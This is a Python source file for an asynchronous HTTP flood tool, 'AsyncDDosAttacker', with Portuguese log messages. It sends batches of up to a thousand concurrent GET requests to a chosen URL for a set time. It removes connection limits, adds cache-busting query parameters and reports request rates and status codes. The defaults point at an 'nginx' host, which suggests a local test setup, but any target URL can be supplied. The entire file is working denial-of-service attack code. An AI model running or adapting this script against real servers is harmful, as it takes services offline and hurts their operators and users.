import asyncio
import aiohttp
import time
import logging
import argparse
import os
from typing import List
import json

logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - %(message)s'
)
logger = logging.getLogger(__name__)

class AsyncDDosAttacker:
    """Async version of DDoS attacker for better performance"""
    
    def __init__(self, target_url: str, concurrency: int = 1000, duration: int = 120):
        self.target_url = target_url
        self.concurrency = concurrency
        self.duration = duration
        self.stats = {
            'requests_sent': 0,
            'responses_received': 0,
            'errors': 0,
            'status_codes': {}
        }
        
    async def make_request(self, session: aiohttp.ClientSession, semaphore: asyncio.Semaphore):
        """Make a single request with proper error handling"""
        async with semaphore:
            try:
                async with session.get(
                    self.target_url,
                    timeout=aiohttp.ClientTimeout(total=3),  # Shorter timeout
                    params={'rand': int(time.time() * 1000000)}
                ) as response:
                    # Don't read response body to save time and memory
                    self.stats['requests_sent'] += 1
                    self.stats['responses_received'] += 1
                    
                    status = response.status
                    self.stats['status_codes'][status] = self.stats['status_codes'].get(status, 0) + 1
                    
            except Exception:
                self.stats['requests_sent'] += 1
                self.stats['errors'] += 1
                
    async def attack_worker(self):
        """Worker that continuously makes requests"""
        semaphore = asyncio.Semaphore(self.concurrency)
        
        connector = aiohttp.TCPConnector(
            limit=0,  # No limit on total connections
            limit_per_host=0,  # No limit per host
            keepalive_timeout=30,
            enable_cleanup_closed=True,
            force_close=False,
            ttl_dns_cache=10
        )
        
        timeout = aiohttp.ClientTimeout(total=5, connect=2)
        
        async with aiohttp.ClientSession(
            connector=connector,
            timeout=timeout,
            headers={
                'User-Agent': 'AsyncDDoSAttacker/1.0',
                'Connection': 'keep-alive'
            }
        ) as session:
            
            end_time = time.time() + self.duration
            
            # Create a large batch of tasks all at once for better performance
            while time.time() < end_time:
                batch_size = min(self.concurrency * 2, 1000)  # Create larger batches
                tasks = []
                
                for _ in range(batch_size):
                    if time.time() >= end_time:
                        break
                    task = asyncio.create_task(self.make_request(session, semaphore))
                    tasks.append(task)
                
                # Wait for this batch to complete before creating the next
                if tasks:
                    await asyncio.gather(*tasks, return_exceptions=True)
                
                # Very brief pause to prevent overwhelming the event loop
                await asyncio.sleep(0.01)
    
    async def run_attack(self):
        """Run the async attack"""
        logger.info(f"Iniciando ataque DDoS assíncrono em {self.target_url}")
        logger.info(f"Concorrência: {self.concurrency} | Duração: {self.duration}s")
        
        start_time = time.time()
        await self.attack_worker()
        elapsed = time.time() - start_time
        
        logger.info("Estatísticas do Ataque:")
        logger.info(f"  Duração: {elapsed:.2f}s")
        logger.info(f"  Requisições enviadas: {self.stats['requests_sent']}")
        logger.info(f"  Respostas recebidas: {self.stats['responses_received']}")
        logger.info(f"  Erros: {self.stats['errors']}")
        logger.info(f"  RPS: {self.stats['requests_sent']/elapsed:.2f}")
        logger.info(f"  Códigos de status: {json.dumps(self.stats['status_codes'], indent=2)}")

if __name__ == "__main__":
    # Read parameters from environment variables or use defaults
    target_host = os.getenv('TARGET_HOST', 'nginx')
    target_port = os.getenv('TARGET_PORT', '80')
    target_endpoint = os.getenv('TARGET_ENDPOINT', '/api/v1/data')
    duration = int(os.getenv('ATTACK_DURATION', '120'))
    concurrency = int(os.getenv('THREADS', '1000'))  # Use THREADS env var for consistency
    
    # Parse command-line arguments (override environment variables)
    parser = argparse.ArgumentParser(description='Async DDoS Attacker')
    parser.add_argument('--host', default=target_host)
    parser.add_argument('--port', default=target_port)
    parser.add_argument('--endpoint', default=target_endpoint)
    parser.add_argument('--duration', type=int, default=duration)
    parser.add_argument('--threads', type=int, default=concurrency, help='Concurrency level')
    parser.add_argument('--url', help='Full target URL (overrides host/port/endpoint)')
    
    args = parser.parse_args()
    
    # Build target URL
    if args.url:
        target_url = args.url
    else:
        target_url = f"http://{args.host}:{args.port}{args.endpoint}"
    
    attacker = AsyncDDosAttacker(target_url, args.threads, args.duration)
    asyncio.run(attacker.run_attack())
